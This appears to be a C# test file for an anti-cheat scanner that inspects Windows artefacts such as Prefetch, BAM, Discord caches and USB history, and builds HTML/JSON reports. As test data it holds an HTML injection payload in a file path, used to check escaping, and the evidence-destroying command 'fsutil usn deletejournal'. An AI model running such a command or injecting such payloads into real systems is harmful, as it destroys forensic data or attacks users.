        Check(host!.StartsWith("https://cdn.discordapp.com/attachments/1/2/loader.exe") && referrer == "https://discord.com/", "Zone.Identifier parsed");
        Check(DiscordTraces.IsDiscordUrl(host) && !DiscordTraces.IsDiscordUrl("https://github.com/x.exe"), "Discord URL recognised");

        byte[] cache = Encoding.Latin1.GetBytes("\0\0_dk_https://discord.com https://cdn.discordapp.com/attachments/123/456/Susano%20Loader.exe?ex=1&is=2\0"
            + "https://cdn.discordapp.com/attachments/123/457/photo.png\0https://media.discordapp.net/attachments/9/8/cfg.zip\0");
        var urls = DiscordTraces.AttachmentUrls(cache).ToList();
        Check(urls.Count == 2 && DiscordTraces.FileNameOf(urls[0]) == "Susano Loader.exe", "programs and archives found in the Discord cache, images ignored");

        (string, string)? Kw(string t) => t.Contains("susano", StringComparison.OrdinalIgnoreCase) ? ("high", "susano") : null;
        var f = DiscordTraces.Assess(new[]
        {
            new DiscordTrace { Kind = "cache", Name = "Susano Loader.exe", Url = urls[0] },
            new DiscordTrace { Kind = "download", Name = "tool.exe", Path = @"C:\Users\a\Downloads\tool.exe", Signed = false },
            new DiscordTrace { Kind = "folder", Name = "version.dll", Path = @"C:\Users\a\AppData\Local\Discord\app-1.0.9271\version.dll", Signed = false },
            new DiscordTrace { Kind = "cache", Name = "cfg.zip", Url = urls[1] },
        }, Kw);
        Check(f[0].Severity == "high" && f[0].Category == "Discord", "cheat name received on Discord = high");
        Check(f[1].Severity == "medium" && f[1].Title.Contains("téléchargé depuis Discord"), "unsigned program downloaded from Discord");
        Check(f[2].Severity == "high" && f[2].Title.Contains("DLL de détournement"), "proxy DLL hidden in Discord's folder");
        Check(f[3].Severity == "low", "plain archive from Discord stays low");
    }

    private static void RealReportFalsePositives()
    {
        Drives.Override['D'] = false; // internal games SSD
        Drives.Override['E'] = true;  // USB key
        try
        {
            var now = DateTime.UtcNow;
            var r = new ScanReport { StartedAt = now };
            r.Bam.Add(new BamEntry(@"C:\Users\player\AppData\Local\Temp\52f8_Veritas-check.zip\Veritas-pote.exe", now.AddMinutes(-5), "S-1"));
            r.Bam.Add(new BamEntry(@"C:\Users\player\Downloads\detect-00000000.exe", now.AddDays(-2), "S-1"));
            r.UserAssist.Add(new UserAssistEntry { Path = @"C:\Users\Public\Desktop\EA SPORTS FC 27.lnk", RunCount = 11, LastRun = now.AddHours(-3) });
            r.UserAssist.Add(new UserAssistEntry { Path = @"D:\VencordInstaller.exe", LastRun = now.AddDays(-20) });
            r.UserAssist.Add(new UserAssistEntry { Path = @"E:\aa\Capcut.exe", RunCount = 3, LastRun = now.AddMinutes(-15) });
            r.Prefetch.Add(new PrefetchEntry
            {
                Name = "CAPCUT.EXE-1.pf", Exe = "CAPCUT.EXE", Path = @"E:\AA\CAPCUT.EXE", RunCount = 5, LastRuns = { now.AddMinutes(-15) },
                Loaded = { @"E:\AA\KEY.TXT", @"C:\USERS\PLAYER\APPDATA\LOCAL\TEMP\TG7478.TMP.EXE" },
            });
            new Heuristics(r, Rules.Load(new List<string>())).Run(new Dictionary<string, string>());
            var f = r.Findings;
            Check(!f.Any(x => (x.Path ?? "").Contains("Veritas-pote")), "old copy of Veritas itself not flagged");
            Check(!f.Any(x => (x.Path ?? "").EndsWith(".lnk")), "shortcuts (.lnk) not flagged as unsigned programs");
            Check(!f.Any(x => (x.Path ?? "").StartsWith(@"D:\")), "second internal disk is not 'a USB key'");
            Check(!f.Any(x => (x.Path ?? "").Contains("detect-")) && f.Any(x => x.Title == "Déjà passé par d'autres outils de PC check"), "other PC-check tools reported as context only");
            Check(f.Any(x => string.Equals(x.Path, @"E:\AA\CAPCUT.EXE", StringComparison.OrdinalIgnoreCase) && x.Severity == "high" && (x.Detail ?? "").Contains("loader") && x.Detail!.Contains("KEY.TXT")), "loader dropping programs in Temp + key file");
            Check(f.Any(x => (x.Path ?? "").StartsWith(@"E:\", StringComparison.OrdinalIgnoreCase) && (x.Detail ?? "").Contains("clé USB")), "USB key still flagged");
        }
        finally { Drives.Override.Clear(); }
    }

    private static void TimelineChecks()
    {
        var now = new DateTime(2026, 12, 8, 17, 30, 0, DateTimeKind.Utc);
        var r = new ScanReport { StartedAt = now };
        r.UsbDevices.Add(new UsbDevice { Name = "SanDisk Cruzer", LastArrival = now.AddMinutes(-30), LastRemoval = now.AddMinutes(-20) });
        r.Prefetch.Add(new PrefetchEntry { Name = "FIREFOX.EXE-1.pf", Path = @"\VOLUME{x-0badf00d}\FIREFOX.EXE", LastRuns = { now.AddMinutes(-28) } });
        r.Bam.Add(new BamEntry(@"\VOLUME{x-0badf00d}\FIREFOX.EXE", now.AddMinutes(-28).AddSeconds(20), "S-1"));
        r.Bam.Add(new BamEntry(@"C:\Windows\explorer.exe", now.AddMinutes(-5), "S-1"));
        r.FileEvents.Add(new FileEvent { Time = now.AddMinutes(-25), Action = "deleted", Name = "Firefox.exe", Folder = @"C:\Users\a\Downloads", Drive = "C:" });
        r.Findings.Add(new Finding { Severity = "high", Title = "Programme suspect exécuté", Detail = "x", Time = now.AddDays(-10) });
        r.Findings.Add(new Finding { Severity = "low", Title = "bruit", Time = now.AddMinutes(-1) });
        r.FileEvents.Add(new FileEvent { Time = now.AddDays(-5), Action = "created", Name = "old.exe", Folder = @"C:\x", Drive = "C:" });
        var t = Timeline.Build(r);
        Check(t.Count(e => e.Kind == "execution") == 1 && t.Any(e => e.Text.StartsWith("Lancé : FIREFOX.EXE")), "same launch seen by Prefetch and BAM merged, Windows programs hidden");
        Check(t.Select(e => e.Kind).SequenceEqual(new[] { "usb", "file", "execution", "usb", "alert" }), "most recent first: USB in → run → delete → USB out, old high alert kept");
        Check(!t.Any(e => e.Text.Contains("bruit") || e.Text.Contains("old.exe")), "low alerts and old plain traces left out");
    }

    private static void SquirrelLeftovers()
    {
        string discord = @"C:\Users\player\AppData\Local\DiscordCanary\app-1.0.1320\DiscordCanary.exe";
        Check(ExtraTraces.IsSquirrelLeftover(discord, p => p == @"C:\Users\player\AppData\Local\DiscordCanary\Update.exe"), "old Discord version folder ignored");
        Check(!ExtraTraces.IsSquirrelLeftover(discord, _ => false), "no Update.exe: still reported");
        Check(!ExtraTraces.IsSquirrelLeftover(@"C:\Users\a\AppData\Local\Temp\x.exe", _ => true), "random path still reported");
    }

    private static void RulesLoadAndMerge()
    {
        var errors = new List<string>();
        var rules = Rules.Load(errors);
        Check(rules.Version.Length >= 10 && errors.Count == 0, $"embedded rules load (version {rules.Version})");
        Check(rules.Keywords.High.Contains("eulen") && rules.KnownApps.ContainsKey("capcut.exe"), "keywords and known apps present");
        Check(rules.VulnerableDrivers.High.Contains("iqvw64e.sys") && rules.DmaDevices.Count >= 3, "driver and DMA rules present");

        rules.Signatures.Add(new SignatureRule { Client = "Test", Sha1 = "ABC", Dps = "2024/01/02:03:04:05", Pcasvc = "0001a000" });
        var panel = new ScanConfig
        {
            Processes = { new ProcessTarget { Name = "dps", Kind = "service", Strings = { new DetectionString { Id = 9, Value = "2024/01/02:03:04:05", Client = "Dup" } } } },
        };
        var merged = Rules.Merge(rules, panel);
        var dps = merged.Processes.Single(p => p.Name.Equals("DPS", StringComparison.OrdinalIgnoreCase));
        Check(dps.Strings.Count == 1 && dps.Strings[0].Id == 9, "panel string kept, built-in duplicate dropped");
        Check(merged.Processes.Any(p => p.Kind == "sha1" && p.Strings.Any(s => s.Value == "abc")), "SHA-1 normalised to lowercase");
    }

    private static void Verdicts()
    {
        var r = new ScanReport();
        Check(ScanEngine.ComputeVerdict(r) == "incomplete", "nothing searched -> incomplete");
        r.ProcessScans.Add(new ProcessScan { Name = "DPS", Status = "ok" });
        Check(ScanEngine.ComputeVerdict(r) == "clean", "all scans ok -> clean");
        r.Findings.Add(new Finding { Severity = "high" });
        Check(ScanEngine.ComputeVerdict(r) == "suspect", "high finding -> suspect");
        r.Detections.Add(new Detection { Type = "memory" });
        Check(ScanEngine.ComputeVerdict(r) == "detected", "signature -> detected");
    }

    private static ScanReport SampleReport()
    {
        var r = new ScanReport
        {
            ScannerVersion = Program.Version, Mode = "check", RulesVersion = "test",
            StartedAt = DateTime.UtcNow.AddMinutes(-3), FinishedAt = DateTime.UtcNow, DurationMs = 184_000,
            System = { MachineName = "DESKTOP-TEST", UserName = "player", OsVersion = "Windows 11 Pro 24H2 (build 26100.1)" },
            Deep = new DeepSummary { FilesSeen = 812_455, ExecutablesChecked = 23_118, ProcessesScanned = 97, MemoryScanned = 9_100_000_000 },
            Security = { SecureBoot = false, TestSigning = true, MemoryIntegrity = false, DefenderRealtime = true },
            Os = { SystemBus = "Nvme", FiveMInstalled = true, FiveMLastUsed = DateTime.UtcNow.AddDays(-20), FirmwareMode = "UEFI",
                   FirmwareEntries = { new FirmwareBootEntry { Id = "Boot0003", Description = "Windows Boot Manager", Path = @"\EFI\Tools\loader.efi", Active = true, Order = 0 } },
                   OtherWindows = { new OtherWindows { Location = @"D:\", LastUsed = DateTime.UtcNow.AddHours(-3), FiveMLastUsed = DateTime.UtcNow.AddHours(-3) } } },
        };
        r.Findings.Add(new Finding
        {
            Severity = "high", Category = "Exécution", Title = "Programme suspect exécuté", Time = DateTime.UtcNow.AddHours(-12),
            Path = @"C:\Users\p\Downloads\aa\Capcut.exe<img src=x onerror=alert(1)>",
            Detail = "porte le nom de Capcut.exe mais n'est pas dans son dossier d'installation, et a été supprimé",
        });
        r.Findings.Add(new Finding { Severity = "high", Category = "Injection", Title = "Exécutable chargé à la main dans Discord.exe", Detail = "Image PE complète en mémoire privée exécutable" });
        r.Detections.Add(new Detection { Type = "pe", Client = "TestCheat", Value = "DPS 2026/12/06:22:41:09", Path = @"D:\x\notes.png", Source = "Fichier sur le disque (en-tête PE)" });
        r.ProcessScans.Add(new ProcessScan { Name = "DPS", Kind = "service", Pid = 1200, Status = "ok", Regions = 300, BytesScanned = 48_000_000, DurationMs = 800 });
        r.ExecutionTraces.Add(new ExecutionTrace { Name = "Capcut.exe", Path = @"C:\Users\p\Downloads\aa\Capcut.exe", Compiled = "2026/12/06:22:41:09", Sources = { "DPS", "PcaSvc" }, Exists = false });
        r.FileEvents.Add(new FileEvent { Time = DateTime.UtcNow.AddHours(-13), Action = "renamed", Name = "Capcut.exe", OldName = "loader_x64.exe", Folder = @"C:\Users\p\Downloads\aa", Drive = "C:" });
        r.UsbDevices.Add(new UsbDevice { Name = "SanDisk Cruzer Blade USB Device", Serial = "4C530001230315", LastArrival = DateTime.UtcNow.AddHours(-1), LastRemoval = DateTime.UtcNow.AddMinutes(-40) });
        r.Drivers.Add(new DriverInfo { Name = "iqvw64e.sys", Path = @"C:\Users\p\AppData\Local\Temp\iqvw64e.sys", Loaded = true, Signed = true, Exists = true });
        r.RecycledExecutables.Add(new RecycledFile { OriginalPath = @"C:\Users\p\Desktop\eulen.exe", StoredPath = @"C:\$Recycle.Bin\S-1-5-21\$RAB12CD.exe", Deleted = DateTime.UtcNow.AddHours(-2) });
        r.HiddenExecutables.Add(@"C:\Users\p\Desktop\notes.png");
        r.Bam.Add(new BamEntry(@"C:\Users\p\Downloads\aa\Capcut.exe", DateTime.UtcNow.AddHours(-12), "S-1-5-21"));
        r.Prefetch.Add(new PrefetchEntry { Name = "CAPCUT.EXE-1A2B3C4D.pf", LastWrite = DateTime.UtcNow.AddHours(-12) });
        r.Commands.Add(new CommandTrace { Source = "PowerShell", Command = "fsutil usn deletejournal /d c:", Reason = "suppression du journal NTFS", Severity = "high" });
        r.InstalledApps.Add(new InstalledApp { Name = "Nova Launcher", Location = @"C:\Users\p\AppData\Local\Programs\Nova", Installed = DateTime.UtcNow.AddDays(-2) });
        r.UserAssist.Add(new UserAssistEntry { Path = @"C:\Users\p\Downloads\aa\Capcut.exe", RunCount = 3, LastRun = DateTime.UtcNow.AddHours(-12) });
        r.Verdict = ScanEngine.ComputeVerdict(r);
        r.Prefetch.Add(new PrefetchEntry { Name = "CAPCUT.EXE-1A2B3C4D.pf", Exe = "CAPCUT.EXE", Path = @"C:\USERS\P\DOWNLOADS\AA\CAPCUT.EXE", RunCount = 3, LastRuns = { DateTime.UtcNow.AddMinutes(-40) }, Loaded = { @"C:\USERS\P\DOWNLOADS\AA\CORE.DLL" } });
        r.Amcache.Add(new AmcacheEntry { Path = @"c:\users\p\downloads\aa\capcut.exe", Sha1 = new string('b', 40), Recorded = DateTime.UtcNow.AddMinutes(-41), Exists = false });
        r.Timeline = Timeline.Build(r);
        return r;
    }

    private static void HtmlReportEscapes()
    {
        string html = HtmlReport.Build(SampleReport());
        Check(html.StartsWith("<!DOCTYPE html>"), "HTML document");
        Check(!html.Contains("<img src=x"), "data from the PC is escaped");
        Check(html.Contains("&lt;img src=x"), "escaped text still shown");
        string text = System.Net.WebUtility.HtmlDecode(html); // accents are written as &#233; entities
        foreach (var section in new[] { "Journal NTFS", "Clés USB", "Pilotes kernel", "Programmes lancés", "DÉTECTÉ", "loader_x64.exe", "Fichier (PE)", @"D:\x\notes.png", "fsutil usn deletejournal", "Nova Launcher", "UserAssist", "Autres Windows", "Chronologie", "Branché : SanDisk", "Amcache", "CORE.DLL" })
            Check(text.Contains(section), $"HTML contains {section}");
    }

    private static void JsonFormat()
    {
        var report = SampleReport();
        string json = JsonSerializer.Serialize(report, Json.Options);
        using var doc = JsonDocument.Parse(json);
        var root = doc.RootElement;
        // Keys the panel reads (panel/static/js/app.js and app/main.py).
        foreach (var key in new[] { "detections", "findings", "process_scans", "execution_traces", "file_events", "usb_devices",
                                    "drivers", "security", "deep", "system", "bam", "prefetch", "recycle_bin", "errors",
                                    "commands", "installed_apps", "user_assist", "os" })
            Check(root.TryGetProperty(key, out _), $"JSON has '{key}'");
        Check(root.GetProperty("file_events")[0].GetProperty("full_path").GetString() == @"C:\Users\p\Downloads\aa\Capcut.exe", "file event full_path");
        Check(root.GetProperty("findings")[0].GetProperty("severity").GetString() == "high", "finding severity");
        Check(root.GetProperty("security").GetProperty("secure_boot").GetBoolean() == false, "security.secure_boot");

        string? output = Environment.GetEnvironmentVariable("VERITAS_SAMPLE_REPORT");
        if (output is not null) File.WriteAllText(output, json);
    }

    /// <summary>Real protocol: fetch the config with a PIN, send a report, as Veritas.exe does.</summary>
    private static async Task<bool> PanelProtocol()
    {
        string? url = Environment.GetEnvironmentVariable("VERITAS_PANEL_URL");
        string? pin = Environment.GetEnvironmentVariable("VERITAS_PIN");
        if (url is null || pin is null) return false;

        using var client = new PanelClient(new Uri(url));
        var config = await client.GetConfigAsync(pin);
        Check(config.Processes.Any(p => p.Name == "DPS" && p.Strings.Count > 0), "config from the panel has the DPS strings");

        var rules = Rules.Load(new List<string>());
        var merged = Rules.Merge(rules, config);
        Check(merged.Processes.Count >= config.Processes.Count, "panel config merged with the built-in rules");

        var report = SampleReport();
        report.Verdict = null;
        Check(await client.SendReportAsync(pin, report, m => Console.WriteLine("    " + m)), "report accepted by the panel");
        try
        {
            await client.GetConfigAsync(pin);
            Check(false, "PIN must be single-use");
        }
        catch (PanelException) { Check(true, "PIN is single-use"); }
        return true;
    }
}
